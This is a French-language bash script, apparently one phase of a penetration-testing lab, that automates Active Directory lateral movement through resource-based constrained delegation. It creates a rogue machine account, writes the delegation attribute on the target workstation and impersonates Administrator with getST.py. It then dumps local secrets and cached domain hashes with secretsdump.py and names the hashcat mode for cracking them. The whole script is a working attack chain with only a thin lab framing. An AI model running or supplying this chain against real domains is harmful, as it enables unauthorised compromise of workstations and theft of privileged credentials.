#!/usr/bin/env bash
#
# Phase 3.7 - Mouvement lateral par delegation basee sur les ressources.
#
# ms-DS-MachineAccountQuota vaut 10 par defaut depuis Windows 2000 : TOUT
# utilisateur authentifie peut creer jusqu'a dix comptes machine. Or un
# compte machine n'est pas un objet anodin -- il possede un mot de passe,
# s'authentifie en Kerberos, et peut se voir deleguer des droits.
#
# La chaine :
#   1. creer un compte machine sous son controle
#   2. l'inscrire dans msDS-AllowedToActOnBehalfOfOtherIdentity du poste vise
#   3. demander un ticket de partage de fichiers au nom de l'administrateur
#   4. recuperer les secrets locaux du poste
#
# Le poste livre alors lui-meme un chemin supplementaire : un condensat de
# connexion mis en cache appartenant a un membre du groupe d'administration.
#
# Usage :
#   ./07-mouvement-lateral.sh
#
cd "$(dirname "$0")" || exit 1
source ./00-commun.sh

banniere "Phase 3.7 : mouvement lateral vers WS02 (etat $ETAT_LAB)"

preuves_init '07-lateral' || exit 1
verifier_horloge || exit 1
verifier_outils addcomputer.py getST.py secretsdump.py bloodyAD || {
    log 'Outils absents, abandon.' ERR
    exit 1
}

butin_charger
exiger_butin 'PIVOT_USER' 'PIVOT_PASS' || exit $?

PIVOT_USER="$(butin_lire 'PIVOT_USER')"
PIVOT_PASS="$(butin_lire 'PIVOT_PASS')"

ORDI_ATTAQUANT='EVIL$'
ORDI_MDP='Evil-Pass-2026!'
CIBLE='WS02'
CIBLE_FQDN="ws02.$DOMAINE_FQDN"

cd "$DOSSIER_PREUVES" || exit 1

# --------------------------------------------------------------------------
# 1. Le point d'appui : le quota de comptes machine
# --------------------------------------------------------------------------
log ''
log '--- 1. Quota de creation de comptes machine ---'

if command -v nxc >/dev/null 2>&1; then
    trace '01-quota-comptes-machine' \
        nxc ldap "$DC_IP" -u "$PIVOT_USER" -p "$PIVOT_PASS" -d "$DOMAINE_FQDN" -M maq
else
    trace '01-quota-comptes-machine' \
        ldapsearch -x -LLL -H ldap://"$DC_IP" \
            -D "$PIVOT_USER@$DOMAINE_FQDN" -w "$PIVOT_PASS" \
            -s base -b "DC=pfa,DC=local" 'ms-DS-MachineAccountQuota'
fi

pause_demo

# --------------------------------------------------------------------------
# 2. Creation du compte machine
# --------------------------------------------------------------------------
log ''
log "--- 2. Creation du compte machine $ORDI_ATTAQUANT ---"

trace '02-creation-compte-machine' \
    addcomputer.py -computer-name "$ORDI_ATTAQUANT" \
        -computer-pass "$ORDI_MDP" \
        -dc-ip "$DC_IP" \
        "$DOMAINE_FQDN/$PIVOT_USER:$PIVOT_PASS"
CODE_CREATION=$?

if [ $CODE_CREATION -ne 0 ]; then
    log ''
    log 'Creation refusee.' OK
    if [ "$ETAT_LAB" != '20-vulnerable' ]; then
        log "Sur $ETAT_LAB, C'EST LE RESULTAT ATTENDU : le quota est a 0." OK
        log "L'attaque RBCD perd son prerequis -- sans compte machine sous" OK
        log "son controle, l'attaquant n'a rien a inscrire dans l'attribut" OK
        log 'de delegation. La chaine casse a sa racine.' OK
        ce_que_ca_prouve "Quota a 0 : l'attaque RBCD ne peut meme pas commencer."
        exit 2
    fi
    log "Sur 20-vulnerable c'est anormal : le quota devrait valoir 10." WARN
    log "Le compte existe peut-etre deja d'une execution precedente." WARN
fi

ce_que_ca_prouve "Un utilisateur sans privilege vient de creer un compte machine."
pause_demo

# --------------------------------------------------------------------------
# 3. Ecriture de la delegation sur la cible
#
# PIEGE DEJA RENCONTRE : rbcd.py d'Impacket echoue ici avec
# "unsupported hash type MD4". Ubuntu 24.04 livre OpenSSL 3, qui a retire
# MD4 ; le chemin LDAP d'Impacket n'a pas de repli, alors que son chemin SMB
# en a un -- ce qui explique qu'addcomputer.py fonctionne juste au-dessus.
# bloodyAD n'a pas cette dependance : on passe par lui.
# --------------------------------------------------------------------------
log ''
log "--- 3. Ecriture de la delegation sur $CIBLE ---"
log "bloodyAD et non rbcd.py : ce dernier reclame MD4, retire d'OpenSSL 3."

trace '03-ecriture-rbcd' \
    bloodyAD --host "$DC_IP" -d "$DOMAINE_FQDN" \
        -u "$PIVOT_USER" -p "$PIVOT_PASS" \
        add rbcd "$CIBLE\$" "$ORDI_ATTAQUANT"
CODE_RBCD=$?

if [ $CODE_RBCD -ne 0 ]; then
    log "Ecriture refusee : le droit sur l'attribut de delegation a ete retire." OK
    [ "$ETAT_LAB" != '20-vulnerable' ] && {
        ce_que_ca_prouve "L'ACE RBCD retiree : le poste ne peut plus etre designe."
        exit 2
    }
    exit 1
fi

# La verification est la piece la plus demonstrative : la reconnaissance
# avait etabli que cet attribut etait ABSENT, et l'outil le confirme en
# signalant qu'aucun descripteur n'existait et qu'il en cree un.
trace '04-verification-attribut-rbcd' \
    bloodyAD --host "$DC_IP" -d "$DOMAINE_FQDN" \
        -u "$PIVOT_USER" -p "$PIVOT_PASS" \
        get object "$CIBLE\$" --attr msDS-AllowedToActOnBehalfOfOtherIdentity

ce_que_ca_prouve "Le poste accepte desormais que notre compte machine agisse en son nom."
pause_demo

# --------------------------------------------------------------------------
# 4. Ticket de service au nom de l'administrateur
# --------------------------------------------------------------------------
log ''
log "--- 4. Ticket de partage de fichiers sur $CIBLE ---"

# PIEGE DEJA RENCONTRE, ET COUTEUX : une variable KRB5CCNAME laissee par la
# phase du ticket forge fait echouer getST.py sur KDC_ERR_TGT_REVOKED, un
# message qui envoie chercher la panne du cote d'une revocation inexistante.
unset KRB5CCNAME
log 'KRB5CCNAME vide : sans cela, le ticket forge de la phase 3.6 serait' OK
log 'reutilise et getST.py echouerait sur KDC_ERR_TGT_REVOKED.' OK

trace '05-getST-cifs-ws02' \
    getST.py -spn "cifs/$CIBLE_FQDN" \
        -impersonate Administrator \
        "$DOMAINE_FQDN/$ORDI_ATTAQUANT:$ORDI_MDP" \
        -dc-ip "$DC_IP"

TICKET=$(ls -1t Administrator*.ccache 2>/dev/null | head -1)
if [ -z "$TICKET" ] || [ ! -s "$TICKET" ]; then
    log 'Aucun ticket obtenu.' WARN
    [ "$ETAT_LAB" != '20-vulnerable' ] && {
        ce_que_ca_prouve "Le controleur refuse de deleguer : la voie laterale est fermee."
        exit 2
    }
    exit 1
fi

log "Ticket obtenu : $TICKET" VULN
pause_demo

# --------------------------------------------------------------------------
# 5. Secrets locaux du poste
# --------------------------------------------------------------------------
log ''
log '--- 5. Recuperation des secrets locaux ---'

export KRB5CCNAME="$DOSSIER_PREUVES/$TICKET"

trace '06-secretsdump-ws02' \
    secretsdump.py -k -no-pass "$CIBLE_FQDN"

# --------------------------------------------------------------------------
# 6. Ce que le poste livre en plus
# --------------------------------------------------------------------------
log ''
log '--- 6. Un chemin supplementaire, offert par le poste ---'

FICHIER="$DOSSIER_PREUVES/06-secretsdump-ws02.txt"
MSCACHE=$(grep -c '\$DCC2\$' "$FICHIER" 2>/dev/null || echo 0)

log "Condensats de connexion mis en cache : $MSCACHE"
if [ "$MSCACHE" -gt 0 ]; then
    grep '\$DCC2\$' "$FICHIER" 2>/dev/null | while IFS= read -r ligne; do
        log "  ${ligne%%:*}" VULN
    done
    log ''
    log 'Ces condensats ne se rejouent pas tels quels, mais ils se cassent'
    log 'hors ligne (hashcat -m 2100). Un poste de travail ordinaire,'
    log 'compromis sans aucun privilege initial, fournit donc un chemin'
    log 'supplementaire vers un compte a privileges.'
    ce_que_ca_prouve "Le poste livre le cache de connexion d'un administrateur."
fi

grep -q 'MACHINE.ACC' "$FICHIER" 2>/dev/null && \
    log 'Cles du compte machine recuperees ($MACHINE.ACC).' VULN
grep -qi 'dpapi_' "$FICHIER" 2>/dev/null && \
    log 'Cles de dechiffrement des secrets locaux recuperees.' VULN

butin_ecrire 'LATERAL_WS02' 'reussi'

# --------------------------------------------------------------------------
log ''
log '--- Bilan ---'
log "Poste $CIBLE compromis sans jamais exploiter de vulnerabilite logicielle :" VULN
log 'quatre fonctionnalites utilisees comme elles ont ete concues.' VULN
log ''
log "Preuves : $DOSSIER_PREUVES"
log ''
log "Nettoyage : le compte machine $ORDI_ATTAQUANT et l'attribut de" WARN
log "delegation sur $CIBLE subsistent dans l'annuaire." WARN
